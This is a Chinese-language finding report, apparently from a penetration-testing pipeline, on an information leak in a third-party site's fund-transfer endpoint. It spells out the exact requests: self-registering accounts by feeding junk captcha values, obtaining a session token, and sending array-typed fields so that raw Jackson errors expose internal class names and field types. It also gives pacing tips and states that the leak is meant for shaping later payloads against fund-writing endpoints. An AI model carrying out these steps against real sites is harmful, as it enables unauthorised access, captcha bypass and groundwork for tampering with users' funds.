# PUT /wps/member/transferUpline Jackson 绑定异常未包装 → DTO 类名与字段精确类型直出

> 来源：task#133 / finding_id 590（finding_checks.verdict=verified，findings.status=confirmed）
> 通用手法参考：kb#184「Jackson 未知字段报错泄露内部类名与 DTO 字段清单」（未知字段→known properties 路线，无需登录态）。
> 本条是**类型错配变体**：需会员会话，但能拿到**字段精确 Java 类型**，两者互补。

## 一句话
把 String 型字段传 JSON 数组，服务端不统一包装 Jackson 异常，HTTP 400 裸文本直出
`com.tcg.gateway.to.request.TransferUplineTO` 与两字段精确类型（均 `java.lang.String`）。

## 影响面
- 泄露内部包路径 `com.tcg.gateway.to.request`、DTO 类名 `TransferUplineTO`；
- 证明 `transferAmount` 与 `password` 精确类型均为 `java.lang.String`（金额服务端按字符串承载，
  构造后续资金写面 payload 时避免误按 BigDecimal）；
- 暴露 WebLogic 容器细节（`weblogic.servlet.internal.ServletInputStreamImpl`）。

## 前置条件
1) 任一有效会员会话（该站可现场两键降级自建，无需真实验证码）：
   a) `GET /wps/session/key/rsa?t=<毫秒>` → 200 / 256 字节十六进制模数（当轮 RSA 公钥，用于构造信封）；
   b) `PUT /wps/member/register/mobile`，头 `Merchant: 78hkdf1 / Device: web / Language: CN / Encryption: <RSA信封> / X-RSA: <模数>`，
      信封内明文 `{"mobileNum":"<手机号>","countryDialingCode":"86","password":"<口令>","confirmPassword":"<口令>","geetestChallenge":"abc","geetestSeccode":"def|jordan"}`
      → 200 `{"success":true,"value":{"customerId":...}}`（现场实测垃圾极验值即可过）；
   c) `POST /wps/session/login`（信封内 `{"username":"<手机号>","password":"<口令>","geetestChallenge":"abc","geetestSeccode":"def|jordan"}`）
      → `value.token` = 裸 token。
2) 信封生成：站点 encrypt.js 的 `{RSA,DES}` 方案——`Encryption` 头放 DES 随机钥的 RSA 加密，`X-RSA` 放当轮 RSA 模数，body 为 DES 密文。
3) **无需资金密码**：异常发生在 DO 绑定阶段，早于模块门与密码门（现场已设资金密码 771234，但不设置同样可触发）。

## 请求（两键同型，各一发即可）
头族：`Merchant: 78hkdf1 / Device: web / Language: CN / Authorization: <裸token> / Encryption: <RSA信封> / X-RSA: <当轮模数> / Content-Type: application/json`

**触发 A（transferAmount 传数组）**
```
PUT https://www.78hk.top/wps/member/transferUpline
体（信封内明文）：{"transferAmount":[1],"password":"<任意字符串>"}
```
→ HTTP/2 400 / 254B，`x-module-id: AGETRANSFERUP3`，无 x-error-code 头，body 裸文本：
```
Can not deserialize instance of java.lang.String out of START_ARRAY token  at [Source: weblogic.servlet.internal.ServletInputStreamImpl@3e4efcf0; line: 1, column: 2] (through reference chain: com.tcg.gateway.to.request.TransferUplineTO["transferAmount"])
```

**触发 B（password 传数组）**
```
体：{"transferAmount":1,"password":["<任意字符串>"]}
```
→ HTTP/2 400 / 249B，同类异常，reference chain `com.tcg.gateway.to.request.TransferUplineTO["password"]`。

## 对照组（证明裸异常仅在 Jackson 绑定阶段，正常路径统一包装在位）
- 合法类型体 `{"transferAmount":1,"password":"<同>"}` → 400/128B `{"success":false,"errorCode":"function.not.available","message":"功能维护中…(#543-hxxug)"}`；
- 等长假名 `/wps/member/transferUplineZZZ9q7` → 500/102B `#855 rest_not_found`。

错误码包装与 rest_not_found 两道包装面都在位，唯独绑定异常裸奔 —— ~250B 裸文本即命中。

## 判据 / 证伪条件
- **命中**：HTTP 400 + ~250B 裸文本 + 含 `Can not deserialize instance of java.lang.String` + `reference chain: com.tcg.gateway.to.request.TransferUplineTO`。
- **证伪**：同探针得到含 `errorCode` 的 JSON 统一包装、或回显不含 reference chain/类名 → 本洞不成立或已修，停止投入。

## 失败时的常见原因
1) 缺 `Authorization` 裸 token 或 `Merchant` 头 → 卡在鉴权/路由层，到不了绑定阶段；
2) `Encryption`/`X-RSA` 信封没按当轮公钥生成 → 网关解不开 body，同样回不到绑定阶段；
3) 端点处于功能维护（errorCode=function.not.available）——不影响本洞，维护门在绑定之后，对照即可区分；
4) 请求节奏：该站对单会话敏感，现场按单线程 ≥1.4s 间隔实测稳定，别并发。

## 现场证据锚点（本地落盘可逐字节复核）
2026-11-09 03:15~03:22 UTC，主机 main-gray.ptr.network，`curl -s --noproxy '*' -4 -k` 单线程，
脚本 `/root/artex/data/tasks/133/i28824/step2.py`；原始报文同目录 `A9_arr_amt.body/.hdr`、`A10_arr_pw.body/.hdr`。
两会话独立复现（A/B 各一次），非偶发。